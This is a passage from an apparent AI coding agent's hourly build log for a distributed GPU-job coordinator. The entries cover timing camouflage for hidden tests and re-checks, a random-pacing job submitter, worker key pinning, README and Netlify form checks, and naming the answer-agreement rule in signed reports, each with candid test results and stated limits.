**Honest limits:** the first 20 normal jobs of a type and the time after the last batch still fall back to the timer (health warns when a job comes out alone). If normal work comes as *single* jobs on a fixed schedule (one every minute on the minute), a job in between is still a hint, and joining a job's second would only make a two-job second stand out instead: send tests on the same schedule. If batches are always exactly the same size, one batch coming out one bigger says one of its jobs was held, though not which. Nothing ran on a GPU.

**What you learned**
1. **When something happens is information too.** Even with the same text, settings, points and deadline, a job that shows up while nothing else does is noticeable. Hiding things means matching the *rhythm* of normal traffic, not just its content.
2. **Camouflage depends on the crowd.** A random time blends in when normal jobs also arrive at random times. When they arrive in batches, the only safe place to hide is inside a batch. That's why the rule first looks at how normal work arrives, then decides.
3. **Every hiding place has a cost.** Waiting for the next batch makes re-checks settle later (up to an hour by default). A cap on the wait keeps the system moving, and a warning tells you when the cap was hit.
4. **Break your own code to test your tests.** Changing the new code on purpose and checking a test fails is how I found 3 tests that looked fine but couldn't actually catch a bug.

## 2026-12-04 (UTC): re-checks and hidden tests no longer come out between the beats of scheduled work (0.5.107)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour's entry wrote down its own open gap: "if normal work comes as *single* jobs on a fixed schedule (one every minute on the minute), a job in between is still a hint". It needs neither the rig nor a decision, so I closed as much of it as can be closed.

**Shown before the fix (old code, in-process coordinator, two rigs taking every job as it comes out):** a submitter's script queues one job every 2 minutes, 120 times. The rule "learn the beat from the public job pages, then call any job more than 2 s off it a test or a re-check" picked out **10 of 10 hidden tests**, and, with AI jobs where every result is re-checked, **90 of 94 re-checks** (the other 4 happened to land on the beat). No normal job was flagged either time.

**Shipped (`steady-work-v1`)**
- **The coordinator notices a schedule, not only batches.** If a task type's newest normal jobs (at least 20) come one at a time, with at least 80% of the gaps between them within 2 s (or 10%, whichever is more) of the middle gap, and that gap is at least 10 s, that type's work "comes on a schedule".
- **Then a held job waits for the next beat.** Same as for batches since 0.5.106: a re-check or hidden test whose random wait is over stays out of sight until the next normal job of its type is queued, and comes out in that same second. One per normal job, the same longest wait (1 hour by default), the same "came out alone" warning if the schedule stops.
- **Operator health:** `held_release` now also lists `scheduled_task_types` (type and its gap in seconds) and `released_on_beat_recently`, with a warning that says plainly what's left (below).
- **Left alone:** work at random moments, work faster than one job every 10 s, and batches (still batches).
- **What didn't change:** the ledger layout, points, the signed job format, anything a rig sends.

**Proof**
- 21 new tests in `tests/test_steady_work.py`. The two "without it" replays show the leak (they must keep leaking with the setting at 0); the two "with it" replays fail on the old code and pass now: **0 of 10 tests and 0 of 95 re-checks** came out off the beat, normal work unchanged.
- I broke the new code 16 ways on purpose. The first round caught 13; the 3 it missed (the 80% line, the 2-second floor, and `<` instead of `<=` at the edge) showed that no test sat right on those lines, so I added three that do. **16 of 16 caught.**
- One older test changed on purpose: the health test in `tests/test_release_with_work.py` now expects the three new fields.
- Lint (ruff): the new test file is clean; `app/ledger.py` and `app/main.py` have the same 8 older findings as before.
- **Full suite on the working tree: 3,300 tests, 3,298 passing, 2 skipped** (the root-only test, as designed, and a release test that only runs on a committed tree).

**Honest limit (operator health says it too):** this can't fully hide a check. A scheduled second that carried a held job has two jobs where normal ones have one, so a rig can tell *one of the two* was held, though not which. In the replay every test shared its second with exactly one normal job. That's better than before (a cheating rig now has to do 2 jobs honestly instead of 1 to dodge each check), but the real fix is on the sending side: have the program that queues work send it at random moments or in batches. Nothing ran on a GPU.

**What you learned**
1. **A steady rhythm is as revealing as a burst.** Last hour fixed work that arrives in clumps; this hour it's work that arrives like a metronome. Either way, anything that breaks the pattern is noticeable.
2. **"Middle value" beats "average" for spotting a beat.** The median gap ignores the odd late or early job, so one slow run of a script doesn't hide its schedule.
3. **Sometimes you can only shrink a leak.** Joining a scheduled job's second turns "this one is a check" into "one of these two is a check". That's a real improvement, and the warning says honestly what's still visible.
4. **A test that sits right on the line is the one that matters.** Three deliberate bugs slipped past at first because every test was comfortably inside or outside the limits. Tests at exactly 80% and exactly 2 seconds caught them.

## 2026-12-04 (UTC): a tool that queues normal work at random moments, so its rhythm can't give checks away (0.5.108)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. The last two entries both ended on the same open limit that the coordinator can't fix alone: when a submitter's script queues work on a fixed beat or in fixed-size batches, a held re-check or hidden test still leaves a trace ("one of these two jobs was held", "this batch is one bigger than usual"), and the fix is "have the program that queues work send it at random moments or in batches". The project had no program for that side. Now it does.

**Shown before (same replay harness as last hour, in-process coordinator, two rigs taking everything):**
- A cron-style script, one job every 120 s, 200 jobs, 20 hidden tests at random moments: **every test came out in a second with exactly two jobs, and every two-job second held a test.**
- A script sending 6 jobs every 12 minutes, 360 jobs: **every batch with a test had 7 or more jobs; no batch without one did.**

**Shipped (`submit-pace-v1`): `python -m app.submit send`**
- **Reads a file of normal jobs** (one JSON object per line, the same fields `POST /v1/jobs` takes) and **checks every line before sending anything**: unknown fields (like a hidden test's `expected_result`, so a test can't go out as normal work by mistake), wrong types, sizes and ranges, broken or tricky JSON. Up to 10 bad lines are named; nothing is sent.
- **`--pace random` (default):** one job at a time, gaps drawn from an exponential distribution around `--mean-gap`. No beat for a rig to learn.
- **`--pace batches`:** groups of jobs sent together, with group sizes drawn from a geometric distribution (`--batch-mean`, default 6), so one extra job never makes a batch look unusual.
- **Safe by default:** the token is read from the environment only (`SUBMITTER_TOKEN`, which can only queue jobs, is preferred), the same URL and reply limits as the operator tools (https or this machine only), `--dry-run` shows the plan without sending, a request limit or pause (`429`/`503`) waits and retries the same line, anything else stops and says "resume with `--start-at N`".
- **Operator health's** two rhythm warnings now name the tool.
- **What didn't change:** the coordinator's rules, the ledger, points, anything a rig sees.

**Proof**
- **After, same harness:** with random pace, no test was put in a normal job's second on purpose, the "no other job within 2 s" rule flags over 90% of normal work too, and a test's distance to its neighbours spots it no better than a coin toss (score 0.47 where 0.5 is a coin and 1.0 catches all; 0.39-0.62 over four more seeds). With geometric batches, every test came out inside a batch and at most 1 of 20 sat in a batch bigger than every batch without one (0, 0 and 1 over three more seeds).
- 46 new tests in `tests/test_submit_pace.py`, including the two "before" replays (they must keep showing the leak) and the two "after" ones.
- I broke the new code 17 ways on purpose (fixed gaps, capped-uniform batch sizes, unknown fields let through, `true` accepted as a number, no cap on the retry wait, endless retries, lost contact reported as "not queued", resume ignored, the operator token preferred, a fixed seed, skipped jobs' waits still slept, bad lines not stopping the run, `llm:generate` keys not checked, a non-text job id accepted, raw coordinator text printed, the health hint dropped, two jobs per "random" send); **17 of 17 caught**.
- Lint (ruff): the new files are clean; `app/main.py` has the same 4 older findings as before.
- **Full suite on the working tree: 3,346 tests, 3,340 passed, 2 skipped, 4 failed only because I started it under `nohup`** (it sets "ignore hang-up", and `tests/test_child_stop.py` checks the hang-up handler starts at the default; I reproduced that: the same file fails 3 under `nohup` and passes 16 of 16 without it). A clean count on the committed tree follows below.

**Honest limits:** it only helps if the program that queues normal work uses it (or does the same itself): the coordinator can't make a submitter's timing random. Random pacing spreads work out, so results come back at random times too. It doesn't choose *what* to send and never sends hidden tests. Nothing ran on a GPU.

**What you learned**
1. **"Memoryless" is the word for timing that gives nothing away.** With exponential gaps, how long it's been since the last job says nothing about when the next one comes. There's no beat to fall off, so a check released at a random moment looks like any other arrival.
2. **The same idea works for batch sizes.** With geometric sizes, a batch of 8 is about as common compared to 7 as 7 is to 6. So "one bigger than usual" means nothing. With "always 6", or "anything from 1 to 12", the biggest batches would be the suspicious ones.
3. **Some leaks are fixed where the data comes from, not where it lands.** The coordinator spent two hours making held jobs match normal work's rhythm, and could only shrink the leak. Making the rhythm itself random removes it.
4. **Your test tools can change the result.** Running the suite under `nohup` made 4 signal tests fail, because `nohup` changes how the program reacts to a hang-up. Same code, different surroundings: always check a failure in a clean run before blaming the code.
- **Full suite on the committed tree (b0340e3), run without `nohup`: 3,346 tests, 3,345 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-05 (UTC): the Quick start works as written, CI keeps it that way, and the worker keeps the key you gave it (0.5.109)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. The last many hours went into ever-finer ways a cheating rig might spot a hidden test. This hour I went back to item 1 of the build's "definition of done" (`prompts/CLAUDE-CODE-IMPLEMENTATION-PROMPT.md`): *fresh clone setup works using documented steps*. Nothing tested that, so I did it by hand.

**Shown before (fresh clone of 0.5.108, new venv, every Quick start line typed exactly as written):**
- Coordinator started, worker enrolled: fine.
- Queuing the demo job: **`403 job creation is disabled (set OPERATOR_TOKEN or SUBMITTER_TOKEN)`**. No step set a token, so a newcomer following the guide could never make a job.
- The worker was started *before* any job existed, said "No queued jobs." and stopped, so the documented order never showed a job being done.
- And a real security slip in the worker: a key given with `--coordinator-key` (the safe way, read out by the operator) was used for that one run and **never saved**. The guide's next step, "later runs reuse the pinned coordinator key", had nothing pinned, so it **trusted whatever key the server sent first** ("First contact: pinned..."). That's exactly what giving the key was meant to prevent. A `--handover-key` given on that run was silently ignored too.

**Shipped**
- **Quick start rewritten** (`prototype/README.md`): one `echo` line makes a random operator token and saves it into `.env` without showing it; terminal 2 queues the demo job *first*, then enrolls and runs the worker, then reads the ledger's live operator view. It also says what you should see at each step.
- **`quickstart-v1`: CI runs it word for word.** `tests/test_quickstart.py` reads the README's shell blocks and runs them in a copy of the prototype folder with a real uvicorn coordinator and the real worker. The only changes: venv/pip lines skipped (the test already runs in an installed environment), port 8000 swapped for a free port, and the `<public key printed above>` placeholder filled in from what block 1 printed. It checks the job was accepted, the ledger shows 1 confirmed point, the token never appears in the output, the key was pinned owner-only, and the later run did *not* fall back to first-contact trust. If someone edits the guide into something that doesn't work, the build goes red.
- **`given-key-pin-v1`: the worker keeps the key you gave it.** Nothing pinned yet: the given key is saved (owner-only) and the worker says so. A pin already there and the given key differs: the worker **stops**, names both fingerprints, and points out that after a planned rotation you just leave the option off (the worker follows the signed handover itself). A given `--handover-key` is pinned too. Pinning the given key never depends on what the server says.
- **Incident plan and `key_rotation` notes updated:** after a stolen-key rotation without a handover key, delete the rig's `data/coordinator.pub` *before* starting it with the new `--coordinator-key`.

**Proof**
- 9 new tests; **7 fail on the old code** (the 2 that pass guard things that already held: a bad key is refused, no literal token in the guide).
- 2 older tests changed on purpose: `test_signing.py` asserted the old behaviour (a given key is *not* saved), and `test_worker_guard.py` expected the job result as the worker's first printed line (the "pinned" line now comes first).
- I broke the new code and the guide 13 ways on purpose (key not saved, saved in another form, handover key ignored, a differing key accepted, the rotation hint dropped, the token line removed or made too short, a typo in the task type, the ledger read without the token, a misspelled option, the later run with another rig name, the token echoed to the screen...). **13 of 13 caught.**
- Lint (ruff): the new test file is clean; `demo_worker.py` has the same 1 older import-order finding as before.
- **Full suite on the committed tree (00f523e): 3,355 tests, 3,354 passing, 1 skipped** (the root-only test, as designed). The first full run, before I updated the 2 older tests, had exactly those 2 failing and nothing else.

**Honest limits:** this proves the guide on Linux with Python 3.13 and curl, with the CPU demo job only. It says nothing about the GPUs, and the venv/pip lines themselves aren't run in the test (CI already installs from the same lock file the same way). Nothing ran on a GPU.

**What you learned**
1. **Docs drift.** Each feature was tested, but nobody re-walked the guide after "you need a token to queue jobs" was added (0.5.19), so the guide quietly broke. A test that runs the guide itself is the cure.
2. **"Pin" means "remember and insist".** Pinning a key is how a worker makes sure it's talking to *your* coordinator. A key used once and forgotten isn't pinned, so the next run starts trusting from scratch.
3. **Trust on first use (TOFU)** means "believe whatever you see the first time, then hold on to it". It's how SSH works when it asks "are you sure you want to connect?". It's fine when nothing can intercept that first contact, and weak when something can. Giving the key out of band (read aloud, on paper) removes that weak moment, but only if the program keeps it.
4. **When two trusted sources disagree, stop and ask a person.** If the key you typed and the key on file differ, guessing which one is right is how attacks slip through. The worker now stops and says why.

## 2026-12-05 (UTC): the GitHub front page tells the truth again, and CI keeps it that way (0.5.110)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour's lesson was "docs drift", so I looked for other drift. The worst was the first page anyone sees on GitHub: the root `README.md`. One unchecked roadmap item needs no decision from you: "Add deployment status to README after the site is actually live".

**Found (root README as of 0.5.109):**
- It listed **4 of the site's 13 pages** (home, contribute, thanks, 404). Mine, Tokenomics, Litepaper, Casino, Meme Lab, Stay Safe, the logbook and the meme thank-you page were missing.
- It called the ticker **"HOES"**. Your decision 5 says **$BNH**.
- It said **"A public deployment URL is not claimed"**, but Netlify has published `main` to boatsnhoes.meme since you set it up on 2026-11-21 (decision 9).
- Its next milestone said **"before building coordinator or reward infrastructure"**. Both have existed for weeks, as tested software.

**Shipped (`readme-pages-v1`)**
- **Root README rewritten.** It has a page table with one line per page, and a deployment section. That section says Netlify publishes whatever is on `main`, that pages on other branches aren't live until merged, and that the live header/redirect check hasn't been run yet (it also says how to run it). It states plainly what is tested (software, in CI, with fake GPUs) and what isn't (nothing has run on the RX 470s, no model pinned). It links to the plan, roadmap, build log, threat model and incident plan, and its next milestone is the one in the roadmap. The honest-status line and the "important distinctions" are kept.
- **`prototype/tests/test_root_readme.py`, 16 tests, run in CI.** They check that every public page is linked from the README and every relative link and `#anchor` in it works, using GitHub's own rule for turning a heading into an anchor. They also check that the honest-status line and the deployment line are still there, that there are no hype or money claims (the same word list that guards the subpages, reused rather than copied), and that the ticker is $BNH. If someone adds a page and forgets the README, the build goes red.

**Proof**
- **On the old README, 4 of the new checks fail**: pages missing, status line, ticker, deployment line.
- I broke the new README 9 ways on purpose: dropped a page, a wrong anchor, a missing file, the "HOES" ticker, the status line cut, "to the moon" added, the deployment line removed, "the RX 470 cards work" claimed, and 404 left unlinked. **9 of 9 caught.**
- Lint (ruff): the new test file is clean.
- **Full suite on the working tree: 3,371 tests, 3,370 passing, 1 skipped** (the root-only test, as designed).

**Honest limits:** a program can check that the README *links* to every page and keeps certain sentences. It can't check that each one-line description stays accurate when a page changes, so that still needs a human eye. Docs only: no site page, coordinator or worker change. Nothing ran on a GPU.

**What you learned**
1. **Your README is your shop window.** GitHub shows it to every visitor, so a stale one quietly tells strangers the wrong ticker and that the site doesn't exist. Fixing it costs nothing, and leaving it wrong costs trust.
2. **An "anchor" is the `#part` of a link** that jumps to a heading. GitHub makes one from each heading: lower case, punctuation dropped, spaces turned into dashes. So "Quick start (Ubuntu)" becomes `#quick-start-ubuntu`. Rename the heading and every link to it silently breaks, which is why the test checks them.
3. **Reuse a rule rather than copy it.** The "no hype" word list already guards the web pages. The README test loads that same list, so if the list ever grows, both get the stricter version. Two copies drift apart.
4. **"Live" means "on `main`".** Netlify only publishes `main`. Everything in PR #5 (Mine, Tokenomics, Litepaper, Casino, Meme Lab, Stay Safe, the logbook) exists on GitHub but isn't on boatsnhoes.meme until you merge it.

## 2026-12-05 (UTC): the site's forms are checked the way Netlify needs them, and the live setup is read from Netlify itself (0.5.111)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. I first looked for more "docs drift" like the last two hours: all 297 `python -m app...` commands in the docs and pages match a real tool, subcommand and option; every setting name the docs tell you to type is real (the only unknown ones are the deliberate typo examples); all 34 links between the 13 Markdown files work. Nothing to fix there. So I turned to the one part of the site that takes things *from* visitors: the two Netlify forms (GPU tester sign-up, Meme Lab).

**Read from Netlify (read-only through the Netlify connector; nothing changed):**
- Production: `https://boatsnhoes.meme`, published from `main` at e9f9336 (the merge of PR #4), state "ready" since 2026-11-23. 4 redirect rules and 1 header rule deployed without errors. Netlify's own secret scan: 451 files, nothing found (565 files in the PR #5 preview, nothing found).
- PR #5 has a working preview at `deploy-preview-5--boatsnhoes-dik6.netlify.app`. This sandbox can't open it (or the live site), so headers still haven't been checked from outside.
- Forms: `gpu-testers` has **1 sign-up, sent 2026-11-22** (I only saw the count), and `memes` (picked up from the PR preview) has none. The fields Netlify registered for both are exactly the fields in the pages.
- **Every deploy reports a failed build plugin** (`plugin_state: failed_plugin`). The site still publishes, and `netlify.toml` asks for no plugin, so one was added in the dashboard. Added to USER_TODO as a 2-minute owner check.

**Shown before:** in a copy of the site I removed `enctype="multipart/form-data"` from the Meme Lab form (pictures would arrive as just a file name), changed the tester form's hidden `form-name` to "gpu-tester" (sign-ups filed under a form that doesn't exist) and its honeypot to "botfield" (the spam trap catches nobody). The old `site_check static` said **OK**.

**Shipped (`netlify-forms-v1`)**
- **`app/netlify_forms.py`, called by `site_check static`** (CI already runs it on every site change). It fails on: a form that posts to the site without `data-netlify`; a Netlify form with no name or not sent with POST; a `form-name` that doesn't match; a honeypot naming no field, or a `required` one; a field with no name, or one name on two different fields (checkbox and radio groups are fine); a file field without `multipart/form-data`, or with `multiple`; one form name with different fields on two pages; and a page script that adds a field Netlify never saw in the HTML.
- Each good form gets a line: `contribute.html: form 'gpu-testers' ready for Netlify (8 fields)`, `meme-lab.html: form 'memes' ready for Netlify (8 fields)`.
- A test pins the real forms' fields to the lists Netlify registered today, so if a field is renamed, the build says so and someone remembers that old and new sign-ups differ.
- Docs: prototype README section, ROADMAP Track A "Configure production domain and HTTPS" checked with the Netlify evidence above (the live header check stays open), the roadmap's stale "GitHub link pending" line fixed, two USER_TODO notes.

**Proof**
- **Before/after:** the three breaks above: old checker OK, new checker 3 fails, each naming the form and what goes wrong.
- 27 new tests in `tests/test_netlify_forms.py`.
- I broke the new code 20 ways on purpose (bare `netlify` attribute ignored, GET assumed to be POST, `form-name` mismatch ignored, a required honeypot allowed, `select` skipped, the file check off, `multiple` allowed, doubled names allowed, radio groups flagged, `form-name` counted as a field, a non-Netlify POST allowed, `.name =` ignored, `FormData` ignored, known `FormData` fields flagged, inline scripts ignored, the cross-page check off, scripts never scanned, scripts scanned on every page, the check not wired in...). **19 of 20 caught; the 20th (`not trap` → `trap is None`) behaves exactly the same, so there's nothing to catch.**
- Lint (ruff): the new files are clean; `app/site_check.py` has the same 2 older findings as before.
- **Full suite on the working tree: 3,398 tests, 3,396 passing, 2 skipped** (the root-only test, as designed, and `test_release`'s "working tree has uncommitted changes" check, which skips until the commit).

**Honest limits:** the script check searches the code for patterns; it doesn't run it, so a field added some other way (a library, a template) wouldn't be seen. It doesn't contact Netlify; today's comparison with Netlify's lists was done once by hand. Nothing here proves what a visitor's browser receives: that is still the live site-check, which needs the workflow on `main`. Nothing ran on a GPU.

**What you learned**
1. **Netlify learns your forms when it deploys, not when someone sends them.** It reads the HTML, writes down each form's fields, and from then on keeps only those fields. A field a script adds later is thrown away without a word. That's why the check looks at the HTML and the scripts.
2. **Sending a file needs a different envelope.** A normal form packs fields like a postcard; a file needs `enctype="multipart/form-data"`, the parcel version. Without it, the browser sends only the file's *name*, and the picture never arrives.
3. **A honeypot is a field only robots fill in.** It's hidden from people; a bot filling every box fills it too, and Netlify drops that sign-up as spam. If it points at a field that doesn't exist, it catches nobody; if it's marked "required", it catches everybody.
4. **"Configured" and "verified" are different claims.** Netlify's records show the domain and HTTPS are set up and the header file was accepted. What a visitor actually receives can only be checked by asking the live site, so that box stays open.
- **On the committed tree (200bb20):** `test_release.py`, the site, README, Quick start and form tests re-run: 181 passed, no skips, so the full count there is 3,397 passing and 1 skipped (the root-only test, as designed). Only docs changed between the full run and the commit.

## 2026-12-05 (UTC): a repeat check, so the "do two answers agree?" rule can be set from real output instead of a guess (0.5.112)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. One weak spot keeps coming up in every Phase 4 note: the rule that decides whether two rigs' AI answers agree ("equal after collapsing spaces") is **a guess**. Threat model #13, the prototype README and the roadmap all say "measure it in Phase 3", but there was no tool to measure it with. If honest cards differ by more than spacing, every honest re-check becomes a "disagreement": tie-breakers pile up and honest rigs get strikes. If the rule is looser than it needs to be, a cheater gets room to fake. So this hour I built the measuring tool, ready for the rig day.

**Shipped (`repeat-check-v1`)**
- **`python -m app.repeat_check collect`** runs one AI job 1-100 times on this machine through the **worker's own code** (the pinned model file is re-hashed, the prompt goes to llama-cli in a private file, the same fixed settings), so each answer is exactly what a worker would send. It saves each answer as `run-001.txt`, `run-002.txt`... in a new owner-only folder, plus a record (`repeat-runs.json`): each answer's fingerprint (sha256) and time, the job's fingerprint (never its question), the pinned model's fingerprint, which card setting was used, and why any run failed.
- **`python -m app.repeat_check compare repeat-card0 repeat-card1`** reads those folders (no GPU needed) and says: how many different answers each card gave, byte for byte and under the current rule; for each different answer, whether it differs only in **spacing** (the rule already accepts that), only in **capital letters**, or in **words**, and at which word; whether card0's usual answer matches card1's (can one re-check the other?); and a plain verdict, "Current rule holds" or not. The saved report has fingerprints, counts and positions, **never the answers' text**, so it can be shared. `--show` prints a few words around each difference on your own screen.
- **It refuses (exit 2)** to compare answers to different jobs or from different model files, two folders with the same name, an answer file someone edited or swapped after the run (its fingerprint no longer matches), and broken or hand-edited records.
- **Docs:** prototype README section, threat model #13, roadmap Track B/Phase 4 notes, a new TASKS line (built) plus an open one (run it on both cards), and a 20-minute step in USER_TODO for after the model is pinned.

**What it looks like** (a fake llama-cli that answers "...sails at dawn" every time on card 0 and wobbles on card 1):

```
6 answers from 2 folder(s); 3 different byte for byte, 2 under the current rule (equal after collapsing whitespace).
- 2 different answers under the current rule (equal after collapsing whitespace): honest re-checks of this job would count as disagreements
- 1 variant(s) differ in words
- card1 doesn't repeat itself: 2 different answers in 3 runs
variant 2: differs from variant 1 only in spacing
variant 3, from word 6:
  1: ...Salty Gull sails at dawn
  3: ...Salty Gull sails at noon
Current rule does not hold yet (see above).
```

**Proof**
- 54 new tests in `tests/test_repeat_check.py`, all with a fake llama-cli written by the test. While writing them, one test caught a design slip: the same job with a different time limit got a different fingerprint, so two cards run with different `timeout_s` would have been refused as "different jobs". The fingerprint now covers only what decides the answer (model, question, length, seed).
- I broke the new code 18 ways on purpose (answer fingerprints not checked, model or job mismatch allowed, a label used twice, the byte-for-byte rule instead of the task's own, letter-case not named, the word position off by one, the time limit in the fingerprint, a verdict from one answer, the folder readable by others, odd file names allowed, terminal codes printed raw, answer text in the report, "true" as text accepted...). **17 caught at first; the 18th (a failed run not changing the exit code) is caught now, after adding a test for it.**
- Ran it by hand end to end with a fake llama-cli (above); it also refused cleanly when the model wasn't pinned.
- Lint (ruff): the new files are clean.
- **Full suite on the working tree: 3,452 tests, 3,450 passing, 2 skipped** (the root-only test, as designed, and `test_release`'s "working tree has uncommitted changes" check, which skips until the commit). The new tests and every docs test were re-run after the last small edits: all pass.

**Honest limits:** nothing here ran a real model or touched a GPU, so nothing has been measured yet; the tool only makes the measurement easy and trustworthy when the rig is ready. It can't tell whether the card did the work (that's `gpu_run`) or whether an answer is *right*, only whether answers repeat. Results from one machine say nothing about another machine's llama.cpp build. The rule itself is unchanged: changing it should wait for real numbers.

**What you learned**
1. **Nondeterminism** means "same input, not always the same output". Computers are supposed to be exact, but GPUs add up thousands of numbers in parallel, and the order can change between runs. With decimals, (a + b) + c isn't always exactly a + (b + c), so a tiny rounding difference can flip which word the model picks next.
2. **A tolerance rule is a promise about honest mistakes.** It says "differences this small don't count as cheating". Too strict and you punish honest people; too loose and cheaters hide inside it. You can only pick it well by measuring what honest machines actually do.
3. **Measure within, then between.** First run the same card ten times (does it agree with itself?), then compare cards (do they agree with each other?). If a card can't even repeat itself, no rule between cards will work, and the fix is in the settings, not the rule.
4. **Share fingerprints, not contents.** The report says *that* answers differ and *where*, using fingerprints and word positions, so you can send it to anyone without giving away the questions or answers.

## 2026-12-05 (UTC): the "do two answers agree?" rule now has a name, and every decision says which rule made it (0.5.113)

**Why this, this hour.** Last hour's repeat check exists so the tolerance rule (two AI answers "agree" when they're equal after collapsing spaces) can be changed once the real cards are measured. While checking what such a change would do, I found it would quietly rewrite history: nothing recorded which rule judged a re-check, a tie-breaker or a hidden test, and the review queue re-ran *today's* rule over old answers.

**Found (on 0.5.112, in-process).** A dispute between "The Salty Hoe" and "the salty hoe" (capital letters count today, so: disagreement). Then I loosened the rule to ignore capitals, the way a later build might. `python -m app.review` then printed:

```
[waiting] e3c4abc7-... (llm:generate, 2 point(s), held 0h 0m)
  why: the audit disagreed; a tie-breaker is queued or running
  - audit by wk-b ...: the salty hoe  [agrees with: original]
  - original by wk-a ...: The Salty Hoe  [agrees with: audit]
```

"The audit disagreed", right above two answers that each "agree" with the other. No warning on the health page, and nothing in the ledger said which rule had decided.

**Shipped (`agree-rule-v1`)**
- **Rules have names.** `byte-exact-v1` (the demo task) and `collapse-whitespace-v1` (AI text). Each task says which one it uses. A name always means the same comparison: a test pins each rule's answer on fixed pairs, so editing a rule in place fails CI. A new rule gets a new name.
- **Every decision records its rule.** Re-check match or mismatch, hidden test passed or failed, tie-breaker majority, unresolved or held: the private audit trail now ends with `[rule=collapse-whitespace-v1]`. Those events were already operator-only and ledger copies drop them, so nothing public changes, and the ledger layout is the same (no new format number).
- **The review queue shows it.** Each case has a `rule:` line. When the rule that judged it differs from today's, it says `CHANGED`, explains that the status came from the old rule, and shows who agreed with whom under both. The health page warns while any such case is held. Nothing is re-judged automatically: that's your call. A rule name from a newer build is shown, never guessed. Cases from before today have no recorded rule and are shown as "not recorded", not flagged.
- **The repeat check names the rule** it measured against (`current_rule_id`), the same name the ledger records.

The same scenario after the change:

```
  rule: CHANGED: judged under collapse-whitespace-v1, today's rule is casefold-test-v1 (no description). The status came from the old rule; 'agrees with' uses today's. Re-judge by hand if they differ
  - audit by wk-b ...: the salty hoe  [agrees with: original; under the old rule: nobody]
  - original by wk-a ...: The Salty Hoe  [agrees with: audit; under the old rule: nobody]
warnings: ["1 held case(s) were judged under a tolerance rule that has since changed, ..."]
```

**Proof**
- 23 new tests in `tests/test_agree_rule.py` and 1 in `tests/test_repeat_check.py`. On the old code the new test file can't even import (the names don't exist); with those names stubbed in, 13 fail.
- I broke the new code 16 ways on purpose (rule left off each kind of decision, the coordinator passing no rule, never flagging a change, flagging cases from before today, the "old rule" column using today's rule, guessing an unknown rule, reading the oldest decision instead of the latest, no health warning, the AI task switched to byte-exact, the whitespace rule edited in place, a parser that accepts any text as a rule name, the repeat report unnamed, the text view hiding the change): **16 of 16 caught.**
- Lint (ruff): the new test file is clean; the changed app files have no new findings.
- **Full suite: 3,474 passed, 2 skipped** on the working tree; **3,475 passed, 1 skipped on the committed tree** (the skip is the root-only test, as designed).

**Honest limits:** the rule itself is unchanged; it should only change with real numbers from the rig. Signed reward reports and public ledger copies don't name the rule yet. A case is flagged only by its latest decision, and only from today on.

**What you learned**
1. **Version your judges, not just your data.** A verdict is only meaningful together with the rule that produced it. If the rule can change, write its name next to every verdict, the same way the reports already carry a scoring version (`sim-points-v1`).
2. **Never edit a rule in place.** Give a changed rule a new name and keep the old one. Then any old decision can be re-checked exactly as it was made, and old and new can be compared side by side.
3. **"Changed" is not "wrong".** A case judged under the old rule may still be right. The software's job is to point it out; a person decides. That's why nothing is re-judged automatically.
4. **Unknown means unknown.** When the tool meets a rule name it has never heard of (say, from a newer version), it says so instead of quietly using today's rule. A confident wrong answer is worse than an honest "I don't know".

## 2026-12-05 (UTC): signed reward reports now say which "do two answers agree?" rule judged each result (0.5.114)

**Why this, this hour.** CI on the open PR is green and nothing is in conflict, and every remaining unchecked item is either your decision or needs the rig. Last hour's entry ended with an honest limit: "Signed reward reports and public ledger copies don't name the rule yet." That's the gap this closes. The rule *will* change once the RX 470s are measured, and a published report that only says "confirmed" can't tell anyone outside whether that meant "confirmed under the old rule" or "under the new one".

**Shipped (`report-rule-v1`)**
- **Each report entry settled by comparing two answers names the rule.** Re-checks, tie-breakers and hidden tests get `"agree_rule": "collapse-whitespace-v1"` (taken from that result's latest comparison). Entries that were never compared (exact SHA-256 checks, unverified, still pending) don't get the key at all.
- **Old reports don't change.** A ledger from before 0.5.113 has no rule names, so its reports come out byte for byte the same, same `report_sha256`. A test pins this.
- **Ledger copies keep the name, and only the name.** On comparison events a copy now keeps exactly `[rule=collapse-whitespace-v1]`: no job ids, no trust tiers, none of the rest of the private text. Copies also keep the comparison events of in-period results that settled after the period ended (common: a re-check finishes a minute after the cut-off), so a signed report that names the rule still re-checks against its copy. That timing was already in the copy, via the re-check's own result.
- **`compare` works across the change.** A copy made before today names no rules. Comparing it with a newer copy that does is accepted, with `rule_names_checked: false`, so you can see the names weren't checked. Everything else (every column, every number) is still compared exactly, and once the older copy names rules, they must match exactly and no other text can be slipped in.

What a signed report looks like now (in-process, the busy test period: one exact job, one AI dispute settled by a tie-breaker, one failed hidden test):

```
exact     {"settlement": "confirmed", "confidence": "exact"}                       (no rule: recomputed, not compared)
llm       {"settlement": "confirmed", "confidence": "replicated", "agree_rule": "collapse-whitespace-v1"}
audit     {"settlement": "held",      "confidence": "schema-only", "agree_rule": "collapse-whitespace-v1"}
challenge {"settlement": "held",      "confidence": "schema-only", "agree_rule": "collapse-whitespace-v1"}
copy details: ['[rule=collapse-whitespace-v1]']
verify against copy: OK
```

**Checked for leaks.** A test already guarantees reports never reveal which result was a hidden test. The rule name doesn't break that: every held result got there through a comparison, and so did every confirmed AI result, so the name adds no new information. That test used to compare every entry's fields with the *first* entry's, which no longer works when some entries have the rule and some don't; it now compares entry by entry with the v1 report and checks that every held entry names a rule.

**Proof**
- 14 new tests in `tests/test_report_rule.py`; before the change, 10 of them failed (the other 3 at that point were the "old things stay the same" checks, which should pass either way). 4 older tests updated, each because it pinned the old promise "a copy holds no event details at all" or "every entry has the same fields".
